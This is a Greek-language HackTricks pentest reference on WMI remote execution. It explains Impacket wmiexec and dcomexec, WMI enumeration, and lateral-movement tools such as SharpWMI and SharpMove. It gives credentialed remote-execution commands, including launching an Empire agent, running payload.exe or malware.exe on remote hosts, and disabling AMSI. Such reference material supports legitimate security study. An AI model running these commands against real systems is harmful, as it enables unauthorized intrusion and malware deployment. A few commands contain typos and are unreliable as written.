# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Επεξήγηση του τρόπου λειτουργίας

Μπορούν να ανοίγονται διεργασίες σε κεντρικούς υπολογιστές όπου είναι γνωστό το όνομα χρήστη και είτε ο κωδικός πρόσβασης είτε το hash, μέσω της χρήσης του WMI. Οι εντολές εκτελούνται μέσω WMI από το Wmiexec, παρέχοντας μια εμπειρία κελύφους μερικώς διαδραστική.

**dcomexec.py:** Χρησιμοποιώντας διαφορετικά τελικά σημεία DCOM, αυτό το script προσφέρει ένα κέλυφος μερικώς διαδραστικό, παρόμοιο με το `wmiexec.py`. Η επιλεγμένη τιμή `-object` επιλέγει το τελικό σημείο· τα υποστηριζόμενα αντικείμενα περιλαμβάνουν τα `MMC20.Application`, `ShellWindows` και `ShellBrowserWindow`, με το τελευταίο να παρέχει την τεχνική Shell Browser Window που επισημαίνεται στην αρχική περιγραφή.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Ανάκτηση εξόδου WMI από το Impacket

Το `wmiexec.py` καλεί το `Win32_Process.Create` μέσω DCOM/WMI, χρησιμοποιώντας τον παρεχόμενο λογαριασμό διαχειριστή. Από προεπιλογή, ανακατευθύνει τα stdout και stderr σε ένα προσωρινό αρχείο, το όνομα του οποίου αρχίζει με `__` και ακολουθείται από μια χρονική σήμανση, στο κοινόχρηστο στοιχείο `ADMIN$` του προορισμού, το διαβάζει μέσω SMB και, στη συνέχεια, το διαγράφει. Επομένως, η ανάκτηση εξόδου απαιτεί πρόσβαση DCOM, καθώς και ένα κοινόχρηστο στοιχείο στο οποίο μπορεί να γίνει εγγραφή από την απομακρυσμένη διεργασία και ανάγνωση μέσω SMB. Η επιλογή `-share` επιλέγει ένα άλλο κοινόχρηστο στοιχείο εξόδου· η επιλογή `-nooutput` εκτελεί την εντολή χωρίς να δημιουργεί σύνδεση SMB ή να ανακτά την έξοδο.<sup>[[4]](#references)</sup>

Ένα αρχείο `__` που εντοπίζεται στο `ADMIN$` μπορεί επομένως να είναι ένα παροδικό τεχνούργημα αποτελέσματος εντολής και όχι ένα εκτελέσιμο αρχείο που έχει τοποθετηθεί εκεί.<sup>[[4]](#references)[[5]](#references)</sup> Η αναφερόμενη περίπτωση χρησιμοποίησε ξεχωριστά [τιμές μητρώου των Windows για προσωρινή αποθήκευση και επιστροφή](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) για εντολές που εκτελέστηκαν μέσω DCOM/CIM· αυτό δεν είναι η προεπιλεγμένη διαδρομή εξόδου SMB του `wmiexec.py`.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Βασικές αρχές του WMI

### <span class="translation-source-anchor" id="namespace"></span>Χώρος ονομάτων

Δομημένο σε ιεραρχία τύπου καταλόγου, το κοντέινερ ανώτατου επιπέδου του WMI είναι το \root, κάτω από το οποίο οργανώνονται πρόσθετοι κατάλογοι, οι οποίοι ονομάζονται χώροι ονομάτων.<sup>[[1]](#references)</sup>
Εντολές για την εμφάνιση των χώρων ονομάτων:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Οι κλάσεις μέσα σε έναν χώρο ονομάτων μπορούν να απαριθμηθούν χρησιμοποιώντας:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Κλάσεις**

Η γνώση του ονόματος μιας κλάσης WMI, όπως win32_process, και του namespace στο οποίο βρίσκεται είναι καθοριστική για κάθε λειτουργία WMI.
Εντολές για την εμφάνιση των κλάσεων που αρχίζουν με `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Κλήση μιας κλάσης:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Μέθοδοι

Οι μέθοδοι, οι οποίες είναι μία ή περισσότερες εκτελέσιμες συναρτήσεις των κλάσεων WMI, μπορούν να εκτελεστούν.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Απαρίθμηση WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>Κατάσταση υπηρεσίας WMI

Εντολές για να επαληθεύσετε αν η υπηρεσία WMI λειτουργεί:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Πληροφορίες συστήματος και διεργασιών

Συλλογή πληροφοριών συστήματος και διεργασιών μέσω WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Για τους επιτιθέμενους, το WMI είναι ένα ισχυρό εργαλείο για την απαρίθμηση ευαίσθητων δεδομένων σχετικά με συστήματα ή τομείς.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Η απομακρυσμένη αναζήτηση μέσω WMI για συγκεκριμένες πληροφορίες, όπως οι τοπικοί διαχειριστές ή οι συνδεδεμένοι χρήστες, είναι εφικτή με προσεκτική σύνταξη εντολών.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Μη αυτόματη απομακρυσμένη αναζήτηση μέσω WMI**

Ο διακριτικός εντοπισμός τοπικών διαχειριστών σε απομακρυσμένο μηχάνημα και συνδεδεμένων χρηστών μπορεί να επιτευχθεί μέσω συγκεκριμένων ερωτημάτων WMI. Το `wmic` υποστηρίζει επίσης την ανάγνωση από ένα αρχείο κειμένου για την ταυτόχρονη εκτέλεση εντολών σε πολλαπλούς κόμβους.<sup>[[1]](#references)</sup>

Για την απομακρυσμένη εκτέλεση μιας διεργασίας μέσω WMI, όπως η εγκατάσταση ενός agent του Empire, χρησιμοποιείται η ακόλουθη δομή εντολής, με την επιτυχή εκτέλεση να υποδεικνύεται από την τιμή επιστροφής "0":<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Αυτή η διαδικασία παρουσιάζει τη δυνατότητα του WMI για απομακρυσμένη εκτέλεση και απαρίθμηση συστήματος, αναδεικνύοντας τη χρησιμότητά του τόσο για τη διαχείριση συστημάτων όσο και για τις δοκιμές διείσδυσης.

## <span class="translation-source-anchor" id="automatic-tools"></span>Αυτόματα εργαλεία

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Θα μπορούσατε επίσης να χρησιμοποιήσετε το **`wmiexec` του Impacket**.


## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Χρήση διαπιστευτηρίων για την παραβίαση υπολογιστών Windows - Μέρος 3 (WMI και WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Οδηγός για αρχάριους στο Impacket Tool Kit, Μέρος 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – Το ransomware 3AM πλήττει ευρωπαϊκά σχολεία](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
